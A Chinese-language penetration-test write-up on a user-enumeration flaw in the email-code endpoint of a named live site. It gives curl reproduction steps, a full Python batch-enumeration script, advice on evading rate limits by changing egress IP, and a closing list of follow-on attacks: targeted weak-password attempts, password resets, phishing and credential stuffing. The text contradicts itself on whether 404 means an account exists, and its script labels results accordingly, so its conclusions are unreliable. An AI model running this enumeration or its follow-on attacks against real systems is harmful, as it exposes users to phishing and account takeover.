# 邮箱验证码接口账号存在性枚举 oracle（purpose=login）

来源：finding_id=1 / task#1，目标 https://maolong.da-ai.cc（2026-11-03 实测）。

## 0. 结论

`POST /api/v1/auth/send-email-code` 在 `purpose=login` 时先查账号再发码：

| 输入 | 响应 |
|---|---|
| 未注册邮箱 | **HTTP 404** `{"detail":{"code":"auth.account_not_found","message":"账号不存在","trace_id":"..."}}` |
| 已注册邮箱 | **HTTP 200** `{"sent":true,"expires_in":300,...}`（真发码） |

零凭据、可重复、差分恒定 —— 未授权即可批量判定任意邮箱是否为本站用户。
注意语义反直觉：**404 = 账号存在**。

## 1. 前置条件

- 目标可达且 `Content-Type: application/json`
- 无需 Cookie / Token
- `purpose` 必须是 `login`（`purpose=register`/`auth` 对已存在地址也走发信，单看状态码不构成 oracle，可用于二次确认）

## 2. 最小复现（先做对照）

```bash
BASE=https://TARGET
H=(-H 'Content-Type: application/json')

# A. 随机未注册地址 → 期望 404 + auth.account_not_found
curl -s -D - "${H[@]}" -X POST "$BASE/api/v1/auth/send-email-code" \
  -d '{"email":"notexist-arbitrary-xyz@example.com","purpose":"login"}'

# B. 已知注册地址 → 期望 200 + sent:true
curl -s -D - "${H[@]}" -X POST "$BASE/api/v1/auth/send-email-code" \
  -d '{"email":"<known_registered_email>","purpose":"login"}'
```

A 得 404 且 body 含 `auth.account_not_found`、B 得 200 且 `sent:true`，oracle 即成立。

## 3. 批量脚本

```bash
python email_enum_oracle.py https://TARGET emails.txt --rate 2.0 --raw
```

脚本源码（同目录 email_enum_oracle.py）：

```python
#!/usr/bin/env python3
"""邮箱验证码接口账号存在性枚举 oracle（purpose=login）

原理：POST /api/v1/auth/send-email-code 在 purpose=login 时先查账号再发码。
  未注册 -> 404 {"detail":{"code":"auth.account_not_found",...}}（不发信）
  已注册 -> 200 {"sent":true,"expires_in":300,...}（真发码）
状态码差异即真/假分叉，零凭据即可批量判定。

用法:
  python email_enum_oracle.py https://target emails.txt [--rate 2.0] [--purpose login]

注意:
  - 200 会真实发信，目标侧有 ~60s 冷却；批量跑请把 rate 放到 >=2s，
    且优先用 unlikely 的随机地址做对照，别把已知账号反复打。
  - 出现 429 时按 rate*5 退避重试一次，再失败记 UNKNOWN。
  - 判定成立前必须先跑一组「已知注册 + 随机未注册」对照。
"""
import argparse
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
H = {"User-Agent": UA, "Content-Type": "application/json", "Accept": "application/json"}
ENDPOINT = "/api/v1/auth/send-email-code"


def probe(base, email, purpose, rate, timeout=20):
    url = base.rstrip("/") + ENDPOINT
    body = {"email": email, "purpose": purpose}
    try:
        r = requests.post(url, headers=H, json=body, timeout=timeout, verify=False)
    except Exception as ex:
        return None, f"ERR {ex}"
    txt = r.text[:300]
    if r.status_code == 404 and "auth.account_not_found" in txt:
        return True, txt
    if r.status_code == 200 and '"sent"' in txt:
        return False, txt
    if r.status_code == 429:
        time.sleep(rate * 5)
        try:
            r = requests.post(url, headers=H, json=body, timeout=timeout, verify=False)
        except Exception as ex:
            return None, f"ERR {ex}"
        txt = r.text[:300]
        if r.status_code == 404 and "auth.account_not_found" in txt:
            return True, txt
        if r.status_code == 200 and '"sent"' in txt:
            return False, txt
    return None, f"{r.status_code} {txt}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("list")
    ap.add_argument("--purpose", default="login")
    ap.add_argument("--rate", type=float, default=2.0)
    ap.add_argument("--raw", action="store_true", help="打印原始回显")
    a = ap.parse_args()

    for line in open(a.list, encoding="utf-8"):
        e = line.strip()
        if not e or e.startswith("#"):
            continue
        exists, raw = probe(a.base, e, a.purpose, a.rate)
        label = "EXISTS" if exists else ("FREE" if exists is False else "UNKNOWN")
        print(f"{label}\t{e}" + (f"\t{raw}" if a.raw else ""), flush=True)
        time.sleep(a.rate)


if __name__ == "__main__":
    main()
```

输出：`EXISTS` = 已注册，`FREE` = 未注册，`UNKNOWN` = 需人工复看。

## 4. 判据与误判排查

- **404 但不是 `auth.account_not_found`** → 路由变了或被前置中间件改写，先抓对照。
- **未注册地址也返回 200/sent** → 该实例的 login 侧不做前置查询，判据失效，改用 `purpose=register` 行为或注册接口冲突码另作判断。
- 全部 400 → 检查 body 字段名与邮箱格式。
- 全部 429/503 → 触发限速或冷却，加大间隔（≥5s）或换出口 IP。
- 504/连接重置 → 发信链路超时，重试一次，仍失败记 UNKNOWN，不要当作"不存在"。

## 5. 实机回显（2026-11-03，多次重复可复现）

```
POST /api/v1/auth/send-email-code {"email":"notexist-arbitrary-xyz@example.com","purpose":"login"}
 → HTTP 404 {"detail":{"code":"auth.account_not_found","message":"账号不存在","trace_id":"..."}}

POST /api/v1/auth/send-email-code {"email":"<registered>","purpose":"login"}
 → HTTP 200 {"sent":true,"expires_in":300,...}
```

## 6. 打完怎么用

- EXISTS 清单 → 管理/运维邮箱猜测（admin@/ops@/root@域）后定向弱口令、密码重置、钓鱼。
- 一旦配合验证码接口无图形码/无频控，可对 EXISTS 地址做验证码爆破或撞库目标筛选。